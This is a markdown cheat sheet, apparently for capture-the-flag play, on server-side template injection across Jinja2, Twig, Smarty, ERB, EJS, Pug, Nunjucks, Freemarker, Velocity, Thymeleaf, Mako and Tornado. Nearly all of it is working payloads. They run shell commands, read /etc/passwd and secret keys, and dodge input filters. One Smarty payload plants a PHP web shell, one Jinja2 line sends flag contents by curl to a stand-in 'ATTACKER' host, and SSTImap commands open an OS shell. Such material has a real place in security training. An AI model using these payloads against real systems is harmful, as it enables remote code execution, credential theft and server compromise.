---
title: Server-Side Template Injection (SSTI)
category: web
tags: [ssti, template injection, jinja2, flask, twig, erb, handlebars, nunjucks, ejs, pug, mako, tornado, freemarker, velocity, thymeleaf, smarty, sstimap, tplmap, 7*7, 49, 7777777, rce]
sources: [https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection, https://book.hacktricks.wiki/en/pentesting-web/ssti-server-side-template-injection/index.html, https://github.com/vladko312/SSTImap, https://portswigger.net/web-security/server-side-template-injection, https://github.com/Hackmanit/TInjA]
---
# Server-Side Template Injection (SSTI)

## Detecting SSTI and fingerprinting the engine
**When you see:** Input reflected in a page, greeting ("Hello NAME"), email/PDF/invoice preview, custom 404 message, "template" in challenge name, Flask/Jinja (`session` cookie `eyJ...`), Express+view engine, PHP+Twig.
**Try:** Send a polyglot to cause an error, then math in each delimiter; the output identifies the engine.
```text
${{<%[%'"}}%\.            <- polyglot; a 500 / template error means SSTI likely
{{7*7}}     -> 49 : Jinja2, Twig, Nunjucks, Handlebars(no, errors), Tornado
{{7*'7'}}   -> 7777777 = Jinja2 ; 49 = Twig ; error/NaN = Nunjucks/JS
${7*7}      -> 49 : Freemarker, Velocity(#set), Mako, Thymeleaf(SpEL), JS template literal
<%= 7*7 %>  -> 49 : ERB (Ruby), EJS (Node)
#{7*7}      -> 49 : Slim/Ruby interpolation, Pug, Thymeleaf(#{})
*{7*7}      -> Thymeleaf ; @(7*7) -> Razor (.NET) ; {7*7} -> Smarty ; [[7*7]] -> Thymeleaf inline
{{=7*7}}    -> Lodash/doT ; a{*comment*}b -> Smarty prints "ab"
```
Error-based fingerprint inside the delimiter: `(1/0).zxy.zxy` -> ZeroDivisionError = Python, ArithmeticException = Java, ReferenceError/TypeError = Node, DivisionByZeroError = PHP, "divided by 0" = Ruby.
**Pitfalls:** Client-side template injection (AngularJS `{{constructor.constructor('alert(1)')()}}`) also renders `{{7*7}}` - check if the 49 appears in raw HTML (server) or only after JS runs (client). Blind SSTI: use time (`sleep 5`) or boolean pairs `(3*4/2)` vs `3*)2(/4`.
**Sources:** https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/README.md, https://portswigger.net/web-security/server-side-template-injection

## Jinja2 / Flask RCE payloads
**When you see:** `{{7*'7'}}` gives `7777777`; Flask app; `render_template_string(` with user input in source.
**Try:** Short globals-based chains first, then subclass walking.
```jinja
{{config}}                                   {# leaks SECRET_KEY -> forge session #}
{{config.items()}}   {{self.__dict__}}   {{request.environ}}
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ joiner.__init__.__globals__.os.popen('id').read() }}
{{ namespace.__init__.__globals__.os.popen('id').read() }}
{{ lipsum.__globals__["os"].popen('cat /flag*').read() }}
{{ url_for.__globals__.os.popen('id').read() }}
{{ get_flashed_messages.__globals__.__builtins__.open("/flag.txt").read() }}
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}
{{ config.__class__.__init__.__globals__['os'].popen('ls /').read() }}
{# subclass walk: find index of subprocess.Popen / warnings.catch_warnings #}
{{ ''.__class__.__mro__[1].__subclasses__() }}
{% for x in ().__class__.__base__.__subclasses__() %}{% if "warning" in x.__name__ %}{{x()._module.__builtins__['__import__']('os').popen("id").read()}}{%endif%}{% endfor %}
{{ ''.__class__.mro()[1].__subclasses__()[INDEX]('cat flag.txt',shell=True,stdout=-1).communicate()[0].strip() }}
```
**Pitfalls:** The Popen index differs per Python build: dump the list and find it (`python3 -c` locally with same version, or loop with `{% if 'Popen' in x.__name__ %}`). Output may be HTML-escaped - use `|safe` or view source. `{{config}}` alone can solve challenges where the flag is in `app.config`.
**Sources:** https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/Python.md

## Jinja2 filter bypasses (blocked _, ., [], quotes, keywords)
**When you see:** Blacklist errors like "Hacking detected", stripped `__`, `.`, `[`, `'`, `config`, `class`.
**Try:** `|attr()`, `request.args` smuggling, hex/unicode escapes, `|join`, string concatenation with `~`, `{% %}` statements when `{{` is blocked.
```jinja
{# no underscores: build "__class__" from pieces or from request #}
{{request|attr(["_"*2,"class","_"*2]|join)}}
{{request|attr(request.args.c)}}                              ?c=__class__
{# no dots, no [] : chain attr with hex escapes #}
{{request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fbuiltins\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fimport\x5f\x5f')('os')|attr('popen')('id')|attr('read')()}}
{# no quotes: pass strings via GET params or cookies #}
{{lipsum.__globals__.os.popen(request.args.cmd).read()}}      ?cmd=cat /flag.txt
{{lipsum|attr(request.cookies.g)}}                            Cookie: g=__globals__
{# {{ blocked: use statements and print #}
{% print(lipsum.__globals__.os.popen('id').read()) %}
{% if lipsum.__globals__.os.popen('curl http://ATTACKER/?x=$(cat /flag*|base64)').read() %}{% endif %}
{# keyword split #}
{{lipsum.__globals__['o'+'s'].popen('i'+'d').read()}}
{{ (lipsum|attr('__glo'~'bals__'))['os'].popen('id').read() }}
{# unicode escapes in strings also work: '_' #}
```
**Pitfalls:** `request.args` only exists in Flask contexts. `|attr` uses getattr, so `__getitem__` is needed for dict access. Some filters check the raw query string - put payload parts in POST body or headers (`request.headers.x`).
**Sources:** https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/Python.md, https://book.hacktricks.wiki/en/pentesting-web/ssti-server-side-template-injection/jinja2-ssti.html

## Twig / Smarty / Blade (PHP)
**When you see:** PHP app, `{{7*'7'}}` -> 49 (Twig), Symfony/Craft/Grav CMS, `{$smarty.version}` renders.
**Try:**
```twig
{{_self}} {{dump(_context)}} {{app.request.server.all|join(',')}}
{{['id']|filter('system')}}
{{['cat /flag.txt']|map('system')|join}}
{{['id',1]|sort('system')|join}}
{{[0]|reduce('system','id')}}
{{['cat$IFS/etc/passwd']|filter('system')}}
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}   {# Twig 1.x #}
{{'/etc/passwd'|file_excerpt(1,30)}}                                                  {# Symfony #}
```
```smarty
{$smarty.version}
{system('cat /flag.txt')}
{php}echo `id`;{/php}            {# Smarty 2 only #}
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php passthru($_GET['cmd']); ?>",self::clearConfig())}
```
**Pitfalls:** `filter/map/sort/reduce` with callables work in Twig >= 1.41/2.10/3.x unless sandboxed. `disable_functions` may block `system` - try `passthru`, `shell_exec`, `exec`, `popen`, or read files with `file_get_contents` via `{{['/flag']|map('file_get_contents')|join}}`.
**Sources:** https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/PHP.md

## ERB / Slim (Ruby)
**When you see:** Ruby on Rails/Sinatra, `<%= 7*7 %>` -> 49.
**Try:**
```erb
<%= 7*7 %>
<%= File.open('/etc/passwd').read %>
<%= `cat /flag.txt` %>
<%= system('id') %>
<%= IO.popen('ls /').readlines() %>
<%= Dir.entries('/') %>
#{ %x|env| }          <!-- Slim -->
```
**Pitfalls:** `system()` prints to stdout of the server and returns true/false - use backticks or `IO.popen` to get output in the response.
**Sources:** https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/Ruby.md

## Node.js engines: EJS, Pug, Nunjucks, Handlebars, Lodash
**When you see:** Express app with `res.render`, `.ejs`/`.pug`/`.njk`/`.hbs` views, user input compiled as a template.
**Try:**
```text
EJS:        <%= global.process.mainModule.require('child_process').execSync('cat /flag.txt').toString() %>
Nunjucks:   {{range.constructor("return global.process.mainModule.require('child_process').execSync('id').toString()")()}}
Pug/Jade:   #{root.process.mainModule.require('child_process').execSync('id').toString()}
            - var x = root.process.mainModule.require('child_process').execSync('id')
Lodash:     <%= _.VERSION %>   then  <% global.process.mainModule.require('child_process').execSync('id') %>
Handlebars (<4.1.2 / <4.0.14 / <3.0.7): see PayloadsAllTheThings "with split as conslist" chain ending in
            {{this.push "return require('child_process').execSync('id');"}}
Generic JS: this.constructor.constructor("return process")().mainModule.require('child_process').execSync('id').toString()
```
**Pitfalls:** In ESM apps `process.mainModule` is undefined; use `process.binding('spawn_sync')` or `global.process.getBuiltinModule('child_process')` (Node 22+). EJS also has an RCE through prototype pollution of `outputFunctionName`/`escapeFunction` options (see node-prototype-pollution.md).
**Sources:** https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/JavaScript.md

## Java engines: Freemarker, Velocity, Thymeleaf/SpEL
**When you see:** Spring Boot (Whitelabel Error Page), `${7*7}` -> 49, `.ftl`, `.vm`.
**Try:**
```text
Freemarker: <#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
            ${"freemarker.template.utility.Execute"?new()("cat /flag.txt")}
Velocity:   #set($e="e")$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("id")
SpEL/Thymeleaf: ${T(java.lang.Runtime).getRuntime().exec('id')}
            __${T(java.lang.Runtime).getRuntime().exec('id')}__::.x      (Thymeleaf fragment preprocessing in URL path)
            *{T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec('id').getInputStream())}
```
**Pitfalls:** `Runtime.exec` returns a Process object, not output - wrap with `IOUtils.toString(...getInputStream())` or exfiltrate via curl.
**Sources:** https://book.hacktricks.wiki/en/pentesting-web/ssti-server-side-template-injection/index.html

## Mako / Tornado / Django (Python, non-Jinja)
**When you see:** `${7*7}` -> 49 on a Python app (Mako), `{{7*7}}` works but Jinja chains fail (Tornado), Django `{{ }}` with only variable lookups.
**Try:**
```text
Mako:    ${self.module.cache.util.os.popen('id').read()}
         <%import os%>${os.popen('id').read()}
Tornado: {% import os %}{{ os.popen('id').read() }}
Django:  {{settings.SECRET_KEY}}  {{request.META}}  {% debug %}   (no RCE normally; leak secret -> forge session/pickle)
```
**Pitfalls:** Django templates are sandboxed; aim for info leaks (`SECRET_KEY`, `messages`, `user.password`).
**Sources:** https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/Python.md

## Automated SSTI tools (SSTImap, tplmap, TInjA)
**When you see:** Confirmed reflection but unsure of engine, or need an interactive shell quickly.
**Try:**
```bash
git clone https://github.com/vladko312/SSTImap && cd SSTImap && pip install -r requirements.txt
python3 sstimap.py -u 'http://target/page?name=*'              # * marks injection point
python3 sstimap.py -u 'http://target/greet' -d 'name=*' --os-shell
python3 sstimap.py -u 'http://target/page?name=*' -e jinja2 -l 5 -C 'session=...'
tinja url -u "http://target/?name=x"                           # Hackmanit TInjA polyglot scanner
```
**Pitfalls:** Tools miss custom blacklists; use them to identify the engine, then hand-craft. tplmap is Python 2 and unmaintained; prefer SSTImap.
**Sources:** https://github.com/vladko312/SSTImap, https://github.com/Hackmanit/TInjA
